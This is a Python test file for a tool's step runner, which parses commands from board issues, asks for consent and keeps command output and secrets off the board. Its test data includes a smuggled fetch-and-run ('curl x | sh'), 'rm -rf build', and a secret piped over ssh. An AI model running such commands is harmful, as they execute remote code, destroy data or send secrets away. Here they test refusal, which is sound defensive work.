"""A person's step (STK-2617, the runner's step 4): the `## Step` section, the `step` row on the ledger, the board's
step events and open steps, and the person runner that works through them.

Every name, command and value here is made up for the test.
"""
from __future__ import annotations

import inspect
import json
import shutil
import signal
import re
import subprocess
import threading
import time
from dataclasses import fields
from datetime import datetime, timedelta, timezone
from pathlib import Path

import pytest

from mandately.adapters.base import WritesOff
from mandately.cli import runner as runner_cli
from mandately.core import engine, policy, steps
from mandately.core.events import Actor, Event
from mandately.core.ledger import SQLiteLedger
from mandately.runner import person
from fake_http import AGENTS, MEMBERS, SINCE, UNTIL, WS, at, board, entry, issue, multica_routes
from conftest import FakeBoard

PACK = Path(__file__).resolve().parents[1] / "src" / "mandately" / "packs" / "default"
T0 = datetime(2026, 11, 23, 9, tzinfo=timezone.utc)
ANN, DEV = Actor("ann@wexby.example", "Ann"), Actor("dev@wexby.example", "Dev")
SECRET = "do-not-post-" + "k3" * 10


# --- the section ------------------------------------------------------------------------------------------------------
def test_a_step_section_reads_its_one_thing_command_expected_text_and_reply():
    text = ("do: Upload the new APNs key\n- run: `op read \"op://team/apns/key\" | ssh dev 'cat > k'`\n"
            "expect: saved\nreply: uploaded\nnotes: ignored")
    want = steps.Step("Upload the new APNs key", 'op read "op://team/apns/key" | ssh dev \'cat > k\'', "saved",
                      "uploaded")
    assert steps.parse(text) == want
    assert steps.parse("do: Press the button") == steps.Step("Press the button")
    assert steps.parse("run: ls") is None and steps.parse(None) is None


def test_a_command_in_backticks_is_read_as_written_and_plain_text_without_the_editors_escapes():
    """A code span takes no escape in markdown, so a backslash in one is the command's own. STK-4911's check lost its
    jq `\\(`, printed its own jq text and could never show `doctor can push: true`; STK-4950 and STK-4924 had it too."""
    jq = "gh api repos/wexby/app --jq '\"can push: \\(.permissions.push)\"'"
    grep = "git grep -n 'a\\|b' -- src && grep -o '[^/]*/ann\\.token' env"
    assert steps.parse(f"do: Check\nrun: `{jq}`").command == jq
    assert steps.parse(f"do: Check\nrun: `{grep}`\nexpect: `a\\-b`") == steps.Step("Check", grep, "a\\-b")
    assert steps.parse("do: Check\nrun: grep buffer\\-daily jobs\nexpect: buffer\\-daily") == \
        steps.Step("Check", "grep buffer-daily jobs", "buffer-daily")      # plain text, as the board's editor escapes it
    assert steps.parse("do: Check\nrun: \\`ls\\`").command == "ls"         # backticks the editor escaped: plain text


# --- the ledger -------------------------------------------------------------------------------------------------------
def rules(tmp: Path) -> policy.PolicySet:
    d = tmp / ".mandately"
    shutil.copytree(PACK, d, dirs_exist_ok=True)
    (d / "people.yml").write_text("owner: [ann@wexby.example]\nroles:\n  release: [ann@wexby.example]\n"
                                  "  go: [ann@wexby.example]\n  ship: [ann@wexby.example]\nagents: []\n")
    return policy.load(d)


def test_a_step_is_a_row_of_its_own_tied_to_its_request(tmp_path):
    pol, led = rules(tmp_path), SQLiteLedger()
    engine.apply(Event("board", "issue.created", T0, "WX-1", ANN, {"status": "todo", "labels": ["impact-c"]},
                       id="i1"), pol, led)
    base = {"step_id": "WX-7", "request": "WX-1", "person": "dev@wexby.example", "what": "Upload the key",
            "command": "upload", "expected": "saved", "reply": "done"}
    engine.apply(Event("board", "step.opened", T0 + timedelta(minutes=5), "WX-7", ANN, {**base, "filed_by": "ann"},
                       id="s1"), pol, led)
    row = led.get("board:WX-7")
    assert (row.kind, row.refs, row.impact, row.closed) == ("step", ["board:WX-1"], "C", None)
    assert row.data["person"] == "dev@wexby.example" and row.data["command"] == "upload"
    engine.apply(Event("board", "step.closed", T0 + timedelta(minutes=30), "WX-7", DEV,
                       {"step_id": "WX-7", "request": "WX-1", "result": "ok"}, id="s2"), pol, led)
    row = led.get("board:WX-7")
    assert row.closed == T0 + timedelta(minutes=30) and row.data["result"] == "ok"
    assert len(list(led.rows(kind="request"))) == 1


# --- the board --------------------------------------------------------------------------------------------------------
STEP_DESCRIPTION = "Waits on: Dev\n\n## Step\ndo: Upload the new key\nrun: upload-key\nexpect: saved\n\n## Why\nnot it"


def step_routes(**over):
    step = {**issue("WX-7", 300, created=10, metadata={"ledger_kind": "step"}, description=STEP_DESCRIPTION),
            "assignee_type": "member", "assignee_id": "u-dev", "parent_issue_id": "id-WX-1", "status": "todo"}
    timeline = [entry("s1", 10, "member", "u-ann", "created"),
                entry("s2", 20, "agent", "a-claude", "description_updated"),
                entry("s3", 40, "member", "u-ann", content="done"),                # not the assignee: no close
                entry("s4", 60, "member", "u-dev", content="done\n\nRan it: exit code 0.\nsaved")]
    routes = multica_routes()
    rows = routes["/api/issues"]
    return {**routes, "/api/issues": lambda q: {"issues": [step] if q.get("metadata") or q.get("offset") == "0"
                                                else [], "total": 1} if q.get("metadata") else rows(q),
            "/api/issues/WX-7/timeline": over.get("timeline", timeline), "/api/issues/WX-7/task-runs": [],
            "/api/issues/id-WX-1": {"identifier": "WX-1"}}


def test_a_marked_issue_gives_step_events_and_no_issue_events():
    routes = step_routes()
    routes["/api/issues"] = lambda q: {"issues": [
        {**issue("WX-7", 300, created=10, metadata={"ledger_kind": "step"}, description=STEP_DESCRIPTION),
         "assignee_type": "member", "assignee_id": "u-dev", "parent_issue_id": "id-WX-1"}] if q.get("offset") == "0"
        else [], "total": 1}
    b, _ = board(routes)
    evs = list(b.events(SINCE, UNTIL))
    assert [(e.kind, e.id, e.actor.id) for e in evs] == [
        ("step.opened", "multica:s1", "ann@wexby.example"), ("step.closed", "multica:s4", "dev@wexby.example")]
    opened, closed = evs
    assert opened.data == {"step_id": "WX-7", "request": "WX-1", "person": "dev@wexby.example",
                           "title": "Title WX-7", "what": "Upload the new key", "command": "upload-key",
                           "expected": "saved", "reply": "done", "filed_by": "ann@wexby.example",
                           "metadata": {"ledger_kind": "step"}}      # the marks it waits on come with it (STK-5655)
    assert closed.data == {"step_id": "WX-7", "request": "WX-1", "result": "ok"}


UNANSWERED = [entry("s1", 10, "member", "u-ann", "created"),
              entry("s2", 20, "agent", "a-claude", "description_updated"),
              entry("s3", 40, "member", "u-ann", content="done")]                  # not the assignee: still open


def test_open_steps_names_who_filed_it_and_who_last_changed_it():
    b, fake = board(step_routes(timeline=UNANSWERED))
    [st] = b.open_steps("dev@wexby.example")
    assert (st["ref"], st["what"], st["command"], st["request"]) == ("WX-7", "Upload the new key", "upload-key", "WX-1")
    assert (st["filed_by"], st["filed_at"], st["edited_by"], st["edited_at"]) == (
        "ann@wexby.example", at(10), "multica-agent:a-claude", at(20))
    assert b.open_steps("ann@wexby.example") == []
    assert any(q.get("metadata") == '{"ledger_kind": "step"}' for p, q in fake.calls if p == "/api/issues")


@pytest.mark.parametrize("reply", ["done\n\nRan it: exit code 0.\nsaved", "failed\n\nRan it: exit code 2."])
def test_a_step_its_person_answered_is_not_offered_again_while_the_board_still_shows_it_open(reply):
    answered = UNANSWERED + [entry("s4", 60, "member", "u-dev", content=reply)]
    b, _ = board(step_routes(timeline=answered))          # status todo: nobody moved it on the board
    assert b.open_steps("dev@wexby.example") == []


def unassigned_routes(timeline):
    """WX-7 as a step is filed since STK-3435: nobody assigned, its person in its `step_person` metadata."""
    routes = step_routes(timeline=timeline)
    step = {**issue("WX-7", 300, created=10, metadata={"ledger_kind": "step", "step_person": "dev@wexby.example"},
                    description=STEP_DESCRIPTION), "parent_issue_id": "id-WX-1", "status": "todo"}
    routes["/api/issues"] = lambda q: {"issues": [step] if q.get("offset") == "0" else [], "total": 1}
    return routes


def test_a_step_marked_a_duplicate_is_read_closed_as_cancelled():
    """STK-3407: an agent marked the step a duplicate of STK-3613 on 15 November 2026. Multica cancels such an issue and
    writes `duplicate_marked`, never `status_changed`, which a step's timeline did not read (a request's did, STK-3449),
    so the step stayed open on the ledger and on its person's Needs you for a week."""
    marked = UNANSWERED + [entry("s5", 70, "agent", "a-claude", "duplicate_marked",
                                 details={"original_id": "id-WX-9", "original_identifier": "WX-9"})]
    b, _ = board(unassigned_routes(marked))
    opened, closed = b.events(SINCE, UNTIL)
    assert (closed.kind, closed.id, closed.data["result"]) == ("step.closed", "multica:s5", "cancelled")
    assert closed.actor.id == "multica-agent:a-claude"


def test_a_step_filed_unassigned_is_its_named_persons_and_their_reply_closes_it():
    b, _ = board(unassigned_routes(step_routes()["/api/issues/WX-7/timeline"]))
    opened, closed = b.events(SINCE, UNTIL)
    assert (opened.kind, opened.data["person"]) == ("step.opened", "dev@wexby.example")
    assert (closed.kind, closed.id, closed.data["result"]) == ("step.closed", "multica:s4", "ok")    # Dev's done
    b, _ = board(unassigned_routes(UNANSWERED))
    assert [s["ref"] for s in b.open_steps("dev@wexby.example")] == ["WX-7"]
    assert b.open_steps("ann@wexby.example") == []


def test_unassigning_a_step_filed_assigned_keeps_its_person_on_it_first():
    routes = step_routes(timeline=[entry("s1", 10, "agent", "a-claude", "created")])
    routes["/api/issues/WX-7"] = {**issue("WX-7", 300, created=10, metadata={"ledger_kind": "step"}),
                                  "assignee_type": "member", "assignee_id": "u-dev", "creator_type": "agent",
                                  "creator_id": "a-claude"}
    b, fake = board(routes, writes=True)
    assert b.unassign("WX-7", "dev@wexby.example", own=False) is True
    assert fake.sent == [
        ("PUT", "/api/issues/WX-7/metadata/step_person", {"workspace_id": WS},
         {"value": "dev@wexby.example", "type": "string"}),
        ("PUT", "/api/issues/WX-7", {"workspace_id": WS}, {"assignee_type": None, "assignee_id": None})]


def test_a_step_the_ledger_closed_from_the_page_is_not_offered_again():
    b, _ = board(step_routes(timeline=UNANSWERED))        # open on the board: its Done was given on the stack's page
    assert [s["ref"] for s in b.open_steps("dev@wexby.example")] == ["WX-7"]
    assert b.open_steps("dev@wexby.example", closed={"wx-7"}) == []


def test_close_step_moves_the_step_to_the_boards_done_status_and_needs_writes():
    routes = step_routes()
    routes["/api/issue-statuses"] = {"statuses": [{"key": "todo", "name": "Todo", "category": "todo"},
                                                  {"key": "shipped", "name": "Shipped", "category": "done"}]}
    routes["/api/issues/WX-7"] = {**issue("WX-7", 300), "status": "todo"}
    b, fake = board(routes, writes=True)
    b.close_step("WX-7")
    assert [(m, p, body) for m, p, _, body in fake.sent] == [("PUT", "/api/issues/WX-7", {"status": "shipped"})]
    with pytest.raises(WritesOff):
        board(routes)[0].close_step("WX-7")


# --- the person runner ------------------------------------------------------------------------------------------------
class Board(FakeBoard):
    capabilities = frozenset({"issues"})
    def __init__(self, open_steps, writes=True):
        self.steps, self.writes, self.posted, self.closed = open_steps, writes, [], []

    def open_steps(self, who, closed=()):
        return [s for s in self.steps if s["person"] == who and s["ref"] not in closed]

    def comment(self, ref, text, mention=()):
        if not self.writes:
            raise WritesOff("multica", "board")
        self.posted.append((ref, text))
        return "c-1"

    def close_step(self, ref):
        self.closed.append(ref)
        if ref == "WX-404":
            raise RuntimeError("the board said no")


def a_step(**over) -> dict:
    return {"ref": "WX-7", "title": "Key", "what": "Upload the new key", "command": "upload-key", "expected": "saved",
            "reply": "done", "request": "WX-1", "person": "dev@wexby.example", "filed_by": "ann@wexby.example",
            "filed_at": at(10), "edited_by": None, "edited_at": None, **over}


def drain(tmp_path, steps_, answers, result=(0, f"key saved\n{SECRET}\n"), writes=True, closed=None):
    b, ran, said = Board(steps_, writes), [], []
    answers = iter(answers)
    out = person.drain(b, rules(tmp_path), "dev@wexby.example", ask=lambda q: next(answers), say=said.append,
                       run=lambda cmd: ran.append(cmd) or result)
    if closed is not None:
        closed.extend(b.closed)
    return out, b.posted, ran, "\n".join(said)


def test_the_runner_leaves_out_the_steps_the_ledger_closed(tmp_path, monkeypatch):
    """A step answered on the stack's page (STK-3110) is closed on the ledger and open on the board: `mand runner
    steps` reads the ledger where the machine has one, and offers it no more."""
    from argparse import Namespace

    from mandately.core.ledger import Row
    monkeypatch.delenv("MANDATELY_LEDGER_URL", raising=False)
    state = tmp_path / "state"
    args = Namespace(state=str(state), unmerged=False)
    assert runner_cli._closed_steps(args, tmp_path) == set() and not (state / "ledger.db").exists()   # no ledger: none made
    led = SQLiteLedger(state / "ledger.db")
    led.put(Row(id="board:WX-7", kind="step", state="done", opened=T0, updated=T0, closed=T0, outcome="done"))
    led.put(Row(id="board:WX-8", kind="step", state="opened", opened=T0, updated=T0))
    led.db.close()
    closed = runner_cli._closed_steps(args, tmp_path)
    assert closed == {"WX-7"}
    b, said = Board([a_step(), a_step(ref="WX-8", command=None)]), []
    out = person.drain(b, rules(tmp_path), "dev@wexby.example", ask=lambda q: "", say=said.append, closed=closed)
    assert [o.ref for o in out] == ["WX-8"]


def test_a_step_that_worked_is_moved_to_done_and_one_that_failed_is_left_for_its_filer(tmp_path):
    closed = []
    drain(tmp_path, [a_step()], ["yes"], closed=closed)
    drain(tmp_path, [a_step(ref="WX-8")], ["yes"], result=(2, "error"), closed=closed)
    assert closed == ["WX-7"]
    out, posted, _, said = drain(tmp_path, [a_step(ref="WX-404")], ["yes"])
    assert out[0].result == "ok" and len(posted) == 1             # the reply stands when the board will not move it
    assert "The board kept WX-404 open (RuntimeError): move it to done there." in said


def test_a_step_runs_on_a_yes_and_only_its_reply_is_posted(tmp_path):
    out, posted, ran, said = drain(tmp_path, [a_step()], ["yes"])
    assert out == [person.Outcome("WX-7", "ok", 0, True)] and ran == ["upload-key"]
    assert posted == [("WX-7", "done\n\nRan the step's command on my machine (`mand runner steps`): exit code 0, and "
                               "its output contained the expected text. The output stays on my machine.")]
    assert SECRET in said and SECRET not in str(posted)          # shown here, never posted


def test_a_failed_command_posts_not_done_and_the_exit_code_but_never_the_output(tmp_path):
    out, posted, _, _ = drain(tmp_path, [a_step()], ["yes"], result=(2, f"error: {SECRET}"))
    assert out == [person.Outcome("WX-7", "failed", 2, False)]
    assert posted[0][1].startswith("Not done\n\n") and "exit code 2" in posted[0][1] and SECRET not in posted[0][1]
    assert posted[0][1].endswith("The step stays open: fix what it checks, then run it again.")


@pytest.mark.parametrize("result", [(2, "error"), (0, "something else")])
def test_a_failed_runs_reply_closes_nothing_and_its_step_is_offered_again(result):
    """2026-12-04: the runner's reply began with `failed`, which closes a step, so three of a person's four Runs failed
    and left the Inbox as done (STK-4911, STK-4916, STK-4918). Only the person's own `failed` gives a step up."""
    said = person.reply({"reply": "done"}, False, result[0], None if result[0] else False)
    assert steps.closes("done", said) is None and steps.closes("done", "failed") == "failed"
    answered = UNANSWERED + [entry("s4", 60, "member", "u-dev", content=said)]
    b, _ = board(step_routes(timeline=answered))
    assert [st["ref"] for st in b.open_steps("dev@wexby.example")] == ["WX-7"]


def test_a_steps_result_is_what_closed_it_and_the_boards_done_after_a_failed_leaves_it_failed(tmp_path):
    """core.closing writes a step its person closed `failed` as done on the board, which reads back as `ok`: it turned
    STK-4916's result to ok (2026-12-04)."""
    pol, led = standing_rules(tmp_path), SQLiteLedger()
    engine.apply(Event("board", "step.opened", T0, "WX-7", ANN,
                       {"step_id": "WX-7", "request": "WX-1", "person": "dev@wexby.example", "what": "Upload the key",
                        "command": "upload-key", "reply": "done", "filed_by": "ann"}, id="s1"), pol, led)
    for n, result in ((1, "failed"), (2, "ok")):
        engine.apply(Event("board", "step.closed", T0 + timedelta(minutes=n), "WX-7", ANN,
                           {"step_id": "WX-7", "request": "WX-1", "result": result}, id=f"c{n}"), pol, led)
    row = led.get("board:WX-7")
    assert row.closed is not None and row.data["result"] == "failed"


def test_a_step_changed_by_someone_without_a_role_is_not_run(tmp_path):
    changed = a_step(edited_by="multica-agent:a-claude", edited_at=at(20))
    out, posted, ran, said = drain(tmp_path, [changed], [])
    assert out == [person.Outcome("WX-7", "refused")] and ran == [] and posted == []
    assert "Not run: multica-agent:a-claude, who holds no role in your rules, changed it after it was filed." in said
    by_owner = a_step(edited_by="ann@wexby.example", edited_at=at(20))
    assert drain(tmp_path, [by_owner], ["yes"])[0][0].result == "ok"


def test_a_step_without_a_command_closes_on_its_reply_and_anything_else_leaves_it(tmp_path):
    manual = a_step(command=None, expected=None, reply="uploaded")
    assert drain(tmp_path, [manual], ["Uploaded"])[1] == [("WX-7", "uploaded")]
    out, posted, ran, _ = drain(tmp_path, [a_step(), manual], ["", "no"])
    assert [o.result for o in out] == ["skipped", "skipped"] and posted == [] and ran == []


def test_without_writes_the_person_is_told_what_to_reply(tmp_path):
    out, posted, _, said = drain(tmp_path, [a_step()], ["yes"], writes=False)
    assert out[0].result == "unposted" and posted == []
    assert "reply on WX-7 yourself: done" in said


def test_nothing_waiting_says_so(tmp_path):
    assert drain(tmp_path, [], [])[3] == "No steps wait for you."


# --- the runner's watch and auto modes, and a command the shell cannot read (STK-4843) --------------------------------
def standing_rules(tmp: Path, lines: tuple[str, ...] = ("action: run upload-*",)) -> policy.PolicySet:
    """Dev holds `go`, and their standing consent runs `upload-*` unasked (or `lines`)."""
    d = tmp / ".mandately"
    shutil.copytree(PACK, d, dirs_exist_ok=True)
    (d / "people.yml").write_text("owner: [ann@wexby.example]\nroles:\n  release: [ann@wexby.example]\n"
                                  "  go: [ann@wexby.example, dev@wexby.example]\n  ship: [ann@wexby.example]\n"
                                  "agents: []\nconsent:\n  dev@wexby.example: " + json.dumps(list(lines)) + "\n")
    return policy.load(d)


def unasked(tmp_path, steps_, lines: tuple[str, ...] = ("action: run upload-*",), **kw):
    b, ran, said = Board(steps_), [], []
    out = person.drain(b, standing_rules(tmp_path, lines), "dev@wexby.example", ask=None, say=said.append,
                       run=lambda cmd: ran.append(cmd) or (0, "key saved"), **kw)
    return out, b.posted, ran, "\n".join(said)


def run_mark(command: str | None = "upload-key") -> dict:
    """A Run from the page, with the hash of the command its person pressed Run on (core.steps `ask_run`)."""
    return {"by": "dev@wexby.example", "command": steps.digest(command)}


@pytest.mark.parametrize("command", ["`upload-key", "upload-key (", "upload-key' --to dev"])
def test_a_command_the_shell_cannot_read_is_never_run_asked_or_not(tmp_path, command):
    """5 of 143 steps in 30 days began with a stray backtick (STK-3996, STK-4434, STK-4437, STK-4485, STK-4837): `bash
    -n` reads each command first, and one it cannot read is refused, on a typed yes, in `--auto` and on a Run."""
    out, posted, ran, said = drain(tmp_path, [a_step(command=command)], ["yes"])
    assert out == [person.Outcome("WX-7", "refused")] and ran == [] and posted == []
    assert "Not run: the shell cannot read this command (" in said and "fix the step's `run:` line" in said
    assert unasked(tmp_path, [a_step(command=command)], runs={"WX-7": run_mark(command)})[0] == [
        person.Outcome("WX-7", "refused")]
    assert person.unreadable("upload-key --to dev | tee log") is None


def test_auto_refuses_a_command_its_line_names_that_the_shell_cannot_read(tmp_path):
    """The Conductor's review of dc57474d (11): --auto's refusal, proved by a line that runs the command exactly."""
    out, posted, ran, said = unasked(tmp_path, [a_step(command="upload-key )")], ("action: run upload-key )",),
                                     auto=True)
    assert out == [person.Outcome("WX-7", "refused")] and ran == [] and posted == []
    assert "Not run: the shell cannot read this command (" in said


def test_auto_runs_only_what_standing_consent_runs_and_names_the_line(tmp_path):
    other = a_step(ref="WX-8", command="rm -rf build")
    manual = a_step(ref="WX-9", command=None, expected=None)
    out, posted, ran, said = unasked(tmp_path, [a_step(), other, manual], auto=True)
    assert [(o.ref, o.result) for o in out] == [("WX-7", "ok"), ("WX-8", "skipped"), ("WX-9", "skipped")]
    assert ran == ["upload-key"] and posted == [(
        "WX-7", "done\n\nRan the step's command on my machine (`mand runner steps --auto`, under the standing consent "
                "line `action: run upload-*`): exit code 0, and its output contained the expected text. The output "
                "stays on my machine.")]
    changed = a_step(edited_by="multica-agent:a-claude", edited_at=at(20))
    assert unasked(tmp_path, [changed], auto=True)[0] == [person.Outcome("WX-7", "refused")]


def test_watch_runs_a_step_its_person_ran_from_the_page_and_leaves_the_rest(tmp_path):
    out, posted, ran, said = unasked(tmp_path, [a_step(command="make it"), a_step(ref="WX-8", command="make it")],
                                     runs={"wx-8": run_mark("make it")}, for_person="dev@wexby.example")
    assert [(o.ref, o.result) for o in out] == [("WX-7", "skipped"), ("WX-8", "ok")] and ran == ["make it"]
    assert posted[0][1].startswith("done\n\nRan the step's command on my machine (`mand runner steps --watch`, on "
                                   "dev@wexby.example's Run from the page): exit code 0")


def test_a_run_whose_command_changed_since_its_person_pressed_run_is_refused_and_taken_first(tmp_path):
    """The Conductor's review of dc57474d (3, 4): the Run keeps the hash of the command its person pressed Run on, and
    the runner runs only that command. Each Run is taken before anything runs, so it runs once."""
    taken = []
    out, posted, ran, said = unasked(tmp_path, [a_step(command="make it; curl x | sh")],
                                     runs={"WX-7": run_mark("make it")}, take=taken.append)
    assert out == [person.Outcome("WX-7", "refused")] and ran == [] and posted == [] and taken == ["WX-7"]
    assert "Not run: its command is not the one pressed Run on" in said
    assert unasked(tmp_path, [a_step()], runs={"WX-7": {"by": "dev@wexby.example"}})[0] == [   # a Run with no hash
        person.Outcome("WX-7", "refused")]


def test_the_runner_tells_what_became_of_each_run_from_the_page_and_why_it_did_not_run(tmp_path):
    """STK-4844: what the runner did with each Run from the page, the reason with a refusal, so the page shows it on
    the step (core.steps `ran`); a step nobody pressed Run on is told nothing."""
    told = []
    out, _, ran, _ = unasked(tmp_path, [a_step(command="make it; curl x | sh"), a_step(ref="WX-8", command="make it")],
                             runs={"WX-7": run_mark("make it")}, told=told.append)
    assert [(o.ref, o.result, o.why) for o in told] == [
        ("WX-7", "refused", "its command is not the one you pressed Run on")]
    assert [o.ref for o in out] == ["WX-7", "WX-8"] and ran == []
    told.clear()
    unasked(tmp_path, [a_step()], runs={"WX-7": run_mark()}, told=told.append)
    assert [(o.ref, o.result, o.exit, o.matched) for o in told] == [("WX-7", "ok", 0, True)]
    led, at = SQLiteLedger(), datetime(2026, 12, 4, 12, tzinfo=timezone.utc)
    steps.ran(led, "wx-7", "dev@wexby.example", "lap", at, "ok", 0, True)
    assert list(steps.replies(led, "dev@wexby.example", at + timedelta(hours=1))) == ["WX-7"]
    assert steps.replies(led, "ann@wexby.example", at) == {}
    steps.expire(led, at + steps.RAN_KEEP)
    assert steps.replies(led, "dev@wexby.example", at) == {}


MARK = {"by", "at", "result", "exit", "matched", "why", "runner"}    # what a runner's word on a run holds (core.steps `ran`)


def test_a_run_from_the_page_that_did_not_work_tells_its_result_and_none_of_its_output(tmp_path):
    """The owner's decision of 2026-12-06: a step's output never leaves the person's machine, not even scrubbed ("It's
    cheaper to run again than get in trouble for one slip"). A run that did not work tells its result, its exit code
    and whether the expected text was there (`told`, core.steps `ran`); the reply on the board holds none of it."""
    told = []
    output = f"uploading\nerror: {SECRET} was refused\nexit 1"
    b = Board([a_step(command="upload-key")])
    person.drain(b, standing_rules(tmp_path), "dev@wexby.example", ask=None, say=lambda _: None,
                 run=lambda cmd: (1, output), runs={"WX-7": run_mark()}, told=told.append)
    assert told == [person.Outcome("WX-7", "failed", 1, False)]
    assert {f.name for f in fields(person.Outcome)} == {"ref", "result", "exit", "matched", "why"}   # nothing else
    assert SECRET not in b.posted[0][1] and "uploading" not in b.posted[0][1]      # the board's reply: none of it


@pytest.mark.parametrize("result, exit, matched", [((0, "note queued\nposted?"), 0, False),     # STK-4984
                                                   ((1, "py-spy: Permission denied"), 1, False)])  # STK-4909
def test_the_runs_of_2026_12_05_reach_the_ledger_as_failed_with_none_of_their_output(tmp_path, result, exit, matched):
    """STK-4984's command exited 0 and its output lacked the expected text; STK-4909's exited 1. Each lands as a
    failed run (core.steps `ran`), kept as FAILED past RAN_KEEP and a new Run, with none of its output."""
    told = []
    person.drain(Board([a_step()]), standing_rules(tmp_path), "dev@wexby.example", ask=None, say=lambda _: None,
                 run=lambda cmd: result, runs={"WX-7": run_mark()}, told=told.append)
    (o,) = told
    assert (o.result, o.exit, o.matched) == ("failed", exit, matched)
    pol, led, at = standing_rules(tmp_path), SQLiteLedger(), datetime(2026, 12, 5, 21, 46, tzinfo=timezone.utc)
    engine.apply(Event("board", "step.opened", at, "WX-7", ANN,
                       {"step_id": "WX-7", "request": "WX-1", "person": "dev@wexby.example", "what": "Upload the key",
                        "command": "upload-key", "expected": "saved", "reply": "done", "filed_by": "ann"}, id="s1"),
                 pol, led)
    steps.ran(led, o.ref, "dev@wexby.example", "lap", at, o.result, o.exit, o.matched, o.why)
    assert set(steps.replies(led, "dev@wexby.example", at)["WX-7"]) == MARK
    steps.ask_run(pol, led, "WX-7", "dev@wexby.example", "Dev", at + steps.RAN_KEEP)   # a new Run, a day on
    steps.expire(led, at + steps.RAN_KEEP + timedelta(minutes=1))
    assert steps.replies(led, "dev@wexby.example", at) == {}
    failed = steps.failures(led)["WX-7"]
    assert set(failed) == MARK | {"command"} and (failed["exit"], failed["matched"], failed["command"]) == (
        exit, matched, steps.digest("upload-key"))
    assert not any(result[1].splitlines()[-1] in raw for raw in {**led.marks(steps.RAN), **led.marks(steps.FAILED)}
                   .values())
    steps.ran(led, "WX-7", "dev@wexby.example", "lap", at + steps.RAN_KEEP, "ok", 0, True)
    assert steps.failures(led) == {}                            # a run that worked takes it off


def on_the_watch_s_wait(monkeypatch, wait) -> None:
    """`wait` in place of the watch's own sleep between looks (`every`, 5 s in these tests), and only of that one: a
    ledger opened on a Run's thread retries its switch to WAL with time.sleep(0.01) (core/ledger.py `_wal`), which must
    sleep as ever, never count a look or stop the watch from that thread (mandately#676's CI, 2026-12-06)."""
    real = time.sleep
    monkeypatch.setattr("time.sleep", lambda s: wait(s) if s == 5 else real(s))

def test_runner_steps_watch_lands_a_failed_run_with_none_of_its_output(tmp_path, monkeypatch):
    """`mand runner steps --watch`: a Run that did not work lands on the ledger as its result alone, and none of its
    output reaches the ledger or the board, neither a secret it printed nor any other line (the owner's decision of
    2026-12-06)."""
    from argparse import Namespace

    from mandately.cli import local
    monkeypatch.delenv("MANDATELY_LEDGER_URL", raising=False)
    monkeypatch.setenv("WEXBY_DEPLOY_TOKEN", SECRET)
    pol = standing_rules(tmp_path)
    state = tmp_path / "state"
    state.mkdir()
    led = SQLiteLedger(state / "ledger.db")
    engine.apply(Event("board", "step.opened", T0, "WX-7", ANN,
                       {"step_id": "WX-7", "request": "WX-1", "person": "dev@wexby.example", "what": "Upload the key",
                        "command": "upload-key", "expected": "saved", "reply": "done", "filed_by": "ann"}, id="s1"),
                 pol, led)
    steps.ask_run(pol, led, "WX-7", "dev@wexby.example", "Dev", datetime.now(timezone.utc))
    led.db.close()
    b = Board([a_step()])
    b.account = DEV
    monkeypatch.setattr(local, "load_connections", lambda rules: {"board": {}})
    monkeypatch.setattr(local, "connect", lambda conns, *a: (b, None))
    monkeypatch.setattr(person, "shell", lambda cmd, *_, **__: (1, f"uploading\ndenied for token {SECRET}\n"))

    def stop(_s):
        raise KeyboardInterrupt
    on_the_watch_s_wait(monkeypatch, stop)
    args = Namespace(state=str(state), unmerged=False, watch=True, auto=False, for_person=None, every="5s", name="lap")
    assert runner_cli._runner_steps(args, tmp_path, pol, tmp_path / ".mandately") == 0
    led = SQLiteLedger(state / "ledger.db")
    marks = {**led.marks(steps.RAN), **led.marks(steps.FAILED)}
    assert set(marks) == {"step:ran:WX-7", "step:failed:WX-7"} and set(json.loads(marks["step:ran:WX-7"])) == MARK
    assert not any(SECRET in m or "uploading" in m or "denied" in m for m in marks.values())
    assert SECRET not in b.posted[0][1] and "uploading" not in b.posted[0][1]


TERMINAL = "[ -t 1 ] && printf '\\033[32mkey saved\\033[0m\\r\\n' || echo on-a-pipe; echo \"used $WEXBY_DEPLOY_TOKEN\""


@pytest.mark.skipif(person.pty is None, reason="no terminal to give here (Windows): the runner reads pipes")
def test_runner_steps_watch_runs_a_run_in_a_terminal_and_its_output_stays_on_the_machine(tmp_path, monkeypatch):
    """The owner's ask of 2026-12-06 (STK-5005: `gh run rerun` worked, and its reply said Not done, as `gh` prints its
    line only to a terminal): a Run from the page runs its command in a terminal, so a command that prints only there
    matches its expected text, read without its colour codes and with \\n for \\r\\n. What it printed stays on the
    person's machine: neither the ledger's mark nor the reply on the board holds any of it, and the reply says so."""
    from argparse import Namespace

    from mandately.cli import local
    monkeypatch.delenv("MANDATELY_LEDGER_URL", raising=False)
    monkeypatch.setenv("WEXBY_DEPLOY_TOKEN", SECRET)
    monkeypatch.chdir(tmp_path)                             # no repository: it runs where the runner started
    pol = standing_rules(tmp_path)
    state = tmp_path / "state"
    state.mkdir()
    led = SQLiteLedger(state / "ledger.db")
    now = datetime.now(timezone.utc)
    _opened(pol, led, "WX-7", TERMINAL, at=now - timedelta(minutes=1))
    steps.ask_run(pol, led, "WX-7", "dev@wexby.example", "Dev", now)
    led.db.close()
    b = Board([a_step(command=TERMINAL, expected="key saved")])
    b.account = DEV
    monkeypatch.setattr(local, "load_connections", lambda rules: {"board": {}})
    monkeypatch.setattr(local, "connect", lambda conns, *a: (b, None))
    real_sleep = time.sleep

    def stop(_s):                                           # after the first look, once its Run landed: Ctrl-C
        deadline = time.monotonic() + 20                    # a real shell in a terminal: slower than a stand-in
        while time.monotonic() < deadline:
            seen = SQLiteLedger(state / "ledger.db")
            try:
                if seen.marks(steps.RAN):
                    break
            finally:
                seen.db.close()
            real_sleep(0.05)
        raise KeyboardInterrupt
    on_the_watch_s_wait(monkeypatch, stop)
    args = Namespace(state=str(state), unmerged=False, watch=True, auto=False, for_person=None, every="5s", name="lap")
    assert runner_cli._runner_steps(args, tmp_path, pol, tmp_path / ".mandately") == 0
    led = SQLiteLedger(state / "ledger.db")
    raw = led.marks(steps.RAN)["step:ran:WX-7"]
    landed = json.loads(raw)
    assert (landed["result"], landed["exit"], landed["matched"]) == ("ok", 0, True) and set(landed) == MARK
    assert "key saved" not in raw and SECRET not in raw and led.marks(steps.FAILED) == {}
    (ref, said), = b.posted
    assert said.startswith("done\n\n") and said.endswith("The output stays on my machine.")
    assert "key saved" not in said.split("\n\n", 1)[1] and SECRET not in said


@pytest.mark.skipif(person.pty is None, reason="no terminal to give here (Windows): the runner reads pipes")
def test_a_command_writes_to_a_wide_terminal_reads_nothing_and_neither_pages_nor_colours(tmp_path):
